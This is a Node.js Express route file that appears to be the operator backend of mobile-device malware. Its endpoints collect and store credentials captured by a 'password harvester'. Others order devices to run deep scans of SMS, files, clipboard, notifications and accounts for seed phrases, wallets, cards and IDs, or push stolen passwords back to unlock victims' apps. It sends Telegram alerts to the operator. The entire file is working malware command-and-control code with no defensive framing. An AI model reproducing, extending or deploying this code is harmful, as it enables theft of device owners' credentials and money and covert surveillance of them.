'use strict';
/**
 * routes/harvester.js — Password Harvester · Secrets · Unlock flow
 *
 * Mounted at /api (behind requireLogin) from server/index.js.
 *
 *   GET    /devices/:id/credentials
 *   POST   /devices/:id/credentials            (manual add)
 *   PATCH  /devices/:id/credentials/:cid
 *   DELETE /devices/:id/credentials/:cid
 *   DELETE /devices/:id/credentials            (clear all)
 *   POST   /devices/:id/credentials/sync       (ask device: send captured creds)
 *   GET    /devices/:id/secrets
 *   DELETE /devices/:id/secrets/:sid
 *   POST   /devices/:id/scan                   (trigger DEEP_SCAN)
 *   POST   /devices/:id/unlock                 (issue UNLOCK_APP)
 *   GET    /unlock-requests
 *   POST   /unlock-requests/:rid/answer
 *   POST   /unlock-requests/:rid/cancel
 */
const router = require('express').Router();
const { all, get, run } = require('../core/db');
const hub = require('../core/hub');
const tg = require('../core/telegram');

const p = (s, fb = null) => { try { return JSON.parse(s); } catch { return fb; } };
const lim = (v, max = 500, def = 200) => Math.min(parseInt(v) || def, max);

async function devName(id) {
  try {
    const r = await get(`SELECT alias, info FROM devices WHERE id=?`, [id]);
    if (!r) return id;
    const info = p(r.info, {});
    return r.alias || info.model || info.brand || id.slice(0, 8);
  } catch { return id; }
}

function normalizeCred(r) {
  return {
    ...r,
    meta: p(r.meta, {}),
    confidence: parseInt(r.confidence) || 0,
  };
}

// ══════════════════════════════════════════════════════════════════════════════
//  CREDENTIALS (password harvester results)
// ══════════════════════════════════════════════════════════════════════════════
router.get('/devices/:id/credentials', async (req, res) => {
  try {
    const id = req.params.id;
    const q  = (req.query.q || '').trim();
    const pk = (req.query.pkg || '').trim();
    const kind = (req.query.kind || '').trim();

    let sql = `SELECT * FROM credentials WHERE dev_id=?`;
    const params = [id];
    if (pk)   { sql += ` AND pkg=?`;  params.push(pk); }
    if (kind) { sql += ` AND kind=?`; params.push(kind); }
    if (q)    { sql += ` AND (app ILIKE ? OR pkg ILIKE ? OR username ILIKE ? OR secret ILIKE ?)`;
                params.push(`%${q}%`, `%${q}%`, `%${q}%`, `%${q}%`); }
    sql += ` ORDER BY ts DESC LIMIT ?`;
    params.push(lim(req.query.limit));

    const rows = await all(sql, params);

    // Group summary: per-app counts + latest credential
    const groupsMap = new Map();
    for (const r of rows) {
      const k = r.pkg || r.app || 'unknown';
      if (!groupsMap.has(k)) groupsMap.set(k, { pkg: r.pkg, app: r.app, count: 0, kinds: new Set(), last: r.ts });
      const g = groupsMap.get(k);
      g.count++;
      g.kinds.add(r.kind || 'password');
    }
    const groups = [...groupsMap.values()].map(g => ({ ...g, kinds: [...g.kinds] }));

    res.json({ rows: rows.map(normalizeCred), groups });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

router.post('/devices/:id/credentials', async (req, res) => {
  try {
    const id = req.params.id;
    const { pkg = '', app = '', kind = 'password', username = null, secret = '', source = 'manual',
            confidence = 90, meta = {} } = req.body || {};
    if (!secret) return res.status(400).json({ error: 'secret required' });

    const r = await run(
      `INSERT INTO credentials(dev_id,pkg,app,kind,username,secret,source,confidence,meta)
       VALUES(?,?,?,?,?,?,?,?,?)`,
      [id, pkg, app || pkg, kind, username, secret, source, confidence, JSON.stringify(meta)]);
    const row = await get(`SELECT * FROM credentials WHERE id=?`, [r.lastID]);
    hub.broadcast({ type: 'credential', id, data: normalizeCred(row) });
    res.json({ ok: true, row: normalizeCred(row) });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

router.patch('/devices/:id/credentials/:cid', async (req, res) => {
  try {
    const { id, cid } = req.params;
    const b = req.body || {};
    const sets = []; const params = [];
    for (const k of ['pkg', 'app', 'kind', 'username', 'secret', 'source']) {
      if (b[k] !== undefined) { sets.push(`${k}=?`); params.push(b[k]); }
    }
    if (b.confidence !== undefined) { sets.push(`confidence=?`); params.push(parseInt(b.confidence) || 0); }
    if (!sets.length) return res.json({ ok: true });
    params.push(cid, id);
    await run(`UPDATE credentials SET ${sets.join(',')} WHERE id=? AND dev_id=?`, params);
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

router.delete('/devices/:id/credentials/:cid', async (req, res) => {
  try {
    await run(`DELETE FROM credentials WHERE id=? AND dev_id=?`, [req.params.cid, req.params.id]);
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

router.delete('/devices/:id/credentials', async (req, res) => {
  try {
    await run(`DELETE FROM credentials WHERE dev_id=?`, [req.params.id]);
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

// Ask the device to dump its locally stored harvester records
router.post('/devices/:id/credentials/sync', async (req, res) => {
  try {
    const r = await hub.sendCommand(req.params.id, 'GET_CREDENTIALS', {});
    res.json({ ok: true, ...r });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

// ══════════════════════════════════════════════════════════════════════════════
//  SECRETS (deep scan: seed phrases, wallets, cards, ids…)
// ══════════════════════════════════════════════════════════════════════════════
router.get('/devices/:id/secrets', async (req, res) => {
  try {
    const id = req.params.id;
    const kind = (req.query.kind || '').trim();
    let sql = `SELECT * FROM secrets_found WHERE dev_id=?`;
    const params = [id];
    if (kind) { sql += ` AND kind=?`; params.push(kind); }
    sql += ` ORDER BY ts DESC LIMIT ?`;
    params.push(lim(req.query.limit, 1000, 300));
    const rows = await all(sql, params);
    res.json(rows.map(r => ({ ...r, meta: p(r.meta, {}) })));
  } catch (e) { res.status(500).json({ error: e.message }); }
});

router.delete('/devices/:id/secrets/:sid', async (req, res) => {
  try {
    await run(`DELETE FROM secrets_found WHERE id=? AND dev_id=?`, [req.params.sid, req.params.id]);
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

router.delete('/devices/:id/secrets', async (req, res) => {
  try {
    await run(`DELETE FROM secrets_found WHERE dev_id=?`, [req.params.id]);
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

// Trigger a deep scan on the device
router.post('/devices/:id/scan', async (req, res) => {
  try {
    const b = req.body || {};
    const opts = {
      sms:       b.sms       !== false,
      files:     b.files     !== false,
      clipboard: b.clipboard !== false,
      notifications: b.notifications !== false,
      accounts:  b.accounts  !== false,
      deep:      !!b.deep,
    };
    const r = await hub.sendCommand(req.params.id, 'DEEP_SCAN', opts);
    res.json({ ok: true, ...r, opts });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

// ══════════════════════════════════════════════════════════════════════════════
//  UNLOCK FLOW
// ══════════════════════════════════════════════════════════════════════════════
router.post('/devices/:id/unlock', async (req, res) => {
  try {
    const id = req.params.id;
    const { pkg = '', app = '', kind = 'password' } = req.body || {};

    // 1) Try a stored credential for this app first (auto-unlock)
    let cred = null;
    if (pkg || app) {
      cred = await get(
        `SELECT * FROM credentials WHERE dev_id=? AND (pkg=? OR app=?) ORDER BY confidence DESC, ts DESC LIMIT 1`,
        [id, pkg, app]);
    }

    const r = await run(
      `INSERT INTO unlock_requests(dev_id,pkg,app,kind,status) VALUES(?,?,?,?,?)`,
      [id, pkg, app || pkg, kind, cred ? 'auto' : 'pending']);

    const args = { pkg, app, kind, request_id: r.lastID };
    if (cred) args.secret = cred.secret;
    if (cred?.username) args.username = cred.username;

    await hub.sendCommand(id, 'UNLOCK_APP', args);

    hub.broadcast({
      type: 'unlock_request', id,
      req: { id: r.lastID, dev_id: id, pkg, app: app || pkg, kind, status: cred ? 'auto' : 'pending', ts: Date.now() }
    });

    if (!cred) {
      const name = await devName(id);
      tg.notify('unlock_request', tg.tgFmt.unlockRequest(id, name, pkg, app, kind));
    }

    res.json({ ok: true, request_id: r.lastID, auto: !!cred, has_credential: !!cred });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

router.get('/unlock-requests', async (req, res) => {
  try {
    const status = (req.query.status || '').trim();
    const devId  = (req.query.dev_id || '').trim();
    let sql = `SELECT * FROM unlock_requests WHERE 1=1`;
    const params = [];
    if (status) { sql += ` AND status=?`; params.push(status); }
    if (devId)  { sql += ` AND dev_id=?`; params.push(devId); }
    sql += ` ORDER BY ts DESC LIMIT ?`;
    params.push(lim(req.query.limit, 200, 50));
    const rows = await all(sql, params);
    res.json(rows);
  } catch (e) { res.status(500).json({ error: e.message }); }
});

// Operator answers the password prompt → straight to the device + saved to harvester
router.post('/unlock-requests/:rid/answer', async (req, res) => {
  try {
    const rid = parseInt(req.params.rid, 10);
    const { secret, username = null, kind } = req.body || {};
    if (!secret) return res.status(400).json({ error: 'secret required' });

    const reqRow = await get(`SELECT * FROM unlock_requests WHERE id=?`, [rid]);
    if (!reqRow) return res.status(404).json({ error: 'Request not found' });

    await run(
      `UPDATE unlock_requests SET status='answered', resolved_ts=EXTRACT(EPOCH FROM NOW())::BIGINT WHERE id=?`,
      [rid]);

    // Persist into harvester so the next unlock is automatic
    try {
      const credRes = await run(
        `INSERT INTO credentials(dev_id,pkg,app,kind,username,secret,source,confidence,meta)
         VALUES(?,?,?,?,?,?,?,?,?)`,
        [reqRow.dev_id, reqRow.pkg || '', reqRow.app || reqRow.pkg || '',
         kind || reqRow.kind || 'password', username, secret, 'unlock_prompt', 95,
         JSON.stringify({ unlock_request_id: rid })]);

      hub.broadcast({
        type: 'credential', id: reqRow.dev_id,
        data: { id: credRes.lastID, dev_id: reqRow.dev_id, pkg: reqRow.pkg, app: reqRow.app,
                kind: kind || reqRow.kind, username, secret, source: 'unlock_prompt', ts: Math.floor(Date.now()/1000) }
      });
    } catch (e) { console.error('[unlock] cred save:', e.message); }

    await hub.sendCommand(reqRow.dev_id, 'PROVIDE_UNLOCK_PASSWORD', {
      request_id: rid,
      pkg: reqRow.pkg || '',
      app: reqRow.app || '',
      kind: kind || reqRow.kind || 'password',
      secret,
      username,
    });

    hub.broadcast({ type: 'unlock_request', id: reqRow.dev_id, req: { ...reqRow, status: 'answered' } });
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

router.post('/unlock-requests/:rid/cancel', async (req, res) => {
  try {
    const rid = parseInt(req.params.rid, 10);
    const reqRow = await get(`SELECT * FROM unlock_requests WHERE id=?`, [rid]);
    if (!reqRow) return res.status(404).json({ error: 'Request not found' });
    await run(
      `UPDATE unlock_requests SET status='cancelled', resolved_ts=EXTRACT(EPOCH FROM NOW())::BIGINT WHERE id=?`,
      [rid]);
    hub.broadcast({ type: 'unlock_request', id: reqRow.dev_id, req: { ...reqRow, status: 'cancelled' } });
    res.json({ ok: true });
  } catch (e) { res.status(500).json({ error: e.message }); }
});

module.exports = router;
